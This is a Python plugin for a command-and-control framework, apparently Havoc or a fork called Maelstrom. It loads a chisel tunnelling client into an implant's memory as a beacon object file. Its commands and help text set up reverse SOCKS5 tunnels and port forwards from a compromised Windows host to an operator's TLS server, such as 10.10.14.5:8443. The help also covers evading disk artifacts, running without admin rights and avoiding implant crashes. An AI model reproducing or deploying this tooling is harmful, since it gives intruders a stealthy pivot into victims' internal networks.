"""chisel-BOF — chisel v3 client in memory as a Coffee COFF BOF (x64).

Runs ObjectFiles/chisel-bof.coffee.x64.o via InlineExecute(..., Threaded=True),
so the Demon main thread returns immediately and keeps checking in.

Server must speak TLS (chisel server --reverse --tls-cert ... --tls-key ... -p 8443).
Self-signed certs are fine (client uses MBEDTLS_SSL_VERIFY_NONE). stock.c always
performs a TLS handshake even for an http:// URL.

Beacon memory requirement: for a ~1.8 MB BOF avoid Module stomp / SEC_IMAGE stomp
allocation in the implant config — use Native/Syscall (NtAllocateVirtualMemory) or
Section map. Tested live on Windows 10 (19045) with Maelstrom Demon, Native/Syscall
allocation and UET disabled, against stock chisel server 1.11.7 (TLS).

Load: GUI Script Manager -> Load -> chisel-bof.py (or: mop script load chisel-bof.py)
Commands: chisel-bof run "<url> <remotes> [flags]" | chisel-bof help
Alias:    chiselbof run ... | chiselbof help
"""
from __future__ import annotations

import os
import re
from struct import calcsize, pack

try:
    from maelstrom import Demon, RegisterCommand
except ImportError:
    from havoc import Demon, RegisterCommand  # type: ignore

try:
    from maelstrom import RegisterModule  # type: ignore
except ImportError:
    try:
        from havoc import RegisterModule  # type: ignore
    except ImportError:
        def RegisterModule(*_a, **_k):
            return None

try:
    Packer  # noqa: B018 - provided by the script host when present
except NameError:
    class Packer:  # same wire format as maelstrom.Packer / havoc Packer (little-endian)
        def __init__(self):
            self.buffer = b""
            self.size = 0

        def getbuffer(self):
            return pack("<L", self.size) + self.buffer

        def addstr(self, s):
            if s is None:
                s = ""
            if isinstance(s, str):
                s = s.encode("utf-8")
            fmt = "<L{}s".format(len(s) + 1)
            self.buffer += pack(fmt, len(s) + 1, s)
            self.size += calcsize(fmt)


CHB_HELP = """chisel-BOF — chisel client in memory (Coffee COFF .o, x64, threaded)
  Privileges: standard user (medium IL) is enough; no admin needed.
  Outbound TCP/TLS from the Demon host to the chisel server must be allowed.

  chisel-bof run "https://SERVER_IP:PORT R:127.0.0.1:1080:socks --max-retry-count 5"
  chisel-bof help

Server (must use TLS and --reverse for R: forwards):
  chisel server --host 0.0.0.0 --port 8443 --reverse --tls-cert cert.pem --tls-key key.pem
  (self-signed certificate is fine — VERIFY_NONE).

Beacon implant memory requirement (IMPORTANT for a ~1.8 MB .o):
  Avoid Module stomp (SEC_IMAGE stomp) allocation for BOFs in the implant config —
  a large .o fails (Failed to execute object file) or crashes Demon under Module stomp.
  Use Native/Syscall (VirtualAlloc / NtAllocateVirtualMemory). Tested with UET disabled.

How it runs: InlineExecute on a CoffeeRunner thread. Demon main thread keeps working
(socks/forward commands and normal tasks run concurrently; verified with getuid).
Remote syntax:
  R:socks                      reverse SOCKS5 on chisel server default port (1080)
  R:127.0.0.1:1080:socks       reverse SOCKS5 on 127.0.0.1:1080 of the chisel server
  R:PORT:HOST:DESTPORT         reverse port forward bound on the chisel server
  (without R: the bind happens on the chisel CLIENT side — target machine)

Lifecycle & stop:
  While go() runs, the MOP bof task stays in state=sent. When go() returns (retry limit
  reached after the server closes, or server shutdown), the task finishes with
  `BOF execution completed` and the memory is cleaned up — Demon stays alive (tested live).
  `job kill` does NOT kill Coffee threads. To stop before retry exhaustion, close the
  chisel server (and let --max-retry-count elapse) or terminate the Demon process.
  Credentials passed via --auth are masked in the console task label.
"""


def _chb_arch(demon):
    a = (getattr(demon, "ProcessArch", "") or "x64").lower()
    return "x86" if a in ("x86", "i386", "i686", "32") else "x64"


def _chb_kit_dir():
    cands = []
    for k in ("CHISEL_BOF_DIR", "MAELSTROM_CHISELBOF"):
        if os.environ.get(k):
            cands.append(os.environ[k])
    try:
        cands.append(os.path.dirname(os.path.abspath(__file__)))
    except (NameError, TypeError):
        pass
    for d in cands:
        if d and os.path.isfile(os.path.join(d, "ObjectFiles", "chisel-bof.coffee.x64.o")):
            return d
    return cands[0] if cands else "."


def _mask_cmdline(s: str) -> str:
    # Never print cleartext password from --auth user:pass or --auth=user:pass in the task label.
    s = re.sub(r"(--auth[= ]+[^\s:=]+):[^\s]+", r"\1:***", s)
    return re.sub(r"(--auth-secret[= ]+)\S+", r"\1***", s)


def chb_help(demonID, *param):
    demon = Demon(demonID)
    demon.ConsoleWrite(demon.CONSOLE_INFO, CHB_HELP)
    return True


def chb_run(demonID, *param):
    demon = Demon(demonID)
    if _chb_arch(demon) != "x64":
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "chisel-BOF is x64 only (no x86 build)")
        return False
    parts = [str(p).strip() for p in param if str(p).strip()]
    if parts and parts[0] == "run":
        parts = parts[1:]
    cmdline = " ".join(parts)
    if not cmdline:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, 'usage: chisel-bof run "https://IP:PORT R:127.0.0.1:1080:socks --max-retry-count 5"')
        return False
    obj = os.path.join(_chb_kit_dir(), "ObjectFiles", "chisel-bof.coffee.x64.o")
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "missing %s — run ./build.sh next to chisel-bof.py" % obj)
        return False
    packer = Packer()
    # Single record with the whole command line -> stock.c pe_tokenize splits flags and quotes itself.
    packer.addstr(cmdline)
    label = "chisel-bof run %s" % _mask_cmdline(cmdline)
    TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, label)
    demon.InlineExecute(TaskID, "go", obj, packer.getbuffer(), True)
    return TaskID


for _mod in ("chisel-bof", "chiselbof"):
    RegisterCommand(chb_help, _mod, "help", "chisel-BOF help (privileges, TLS, beacon memory, stop)", 0, "", f"{_mod} help")
    RegisterCommand(
        chb_run,
        _mod,
        "run",
        "[permissions: low-priv user; needs TLS chisel server, non-Module-stomp Alloc] In-memory chisel client COFF BOF (threaded)",
        0,
        "<https://IP:PORT R:... [flags]>",
        'chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:1080:socks --max-retry-count 5"',
    )

RegisterModule(
    "chisel-bof",
    "Chisel v3 client in memory as a Coffee COFF .o (no exe on disk, threaded)",
    "API Only",
    'chisel-bof run "https://IP:PORT R:127.0.0.1:1080:socks [--auth u:p] [--max-retry-count N]"',
    'chisel-bof run "https://10.10.14.5:8443 R:127.0.0.1:1080:socks --max-retry-count 5"',
    "",
)
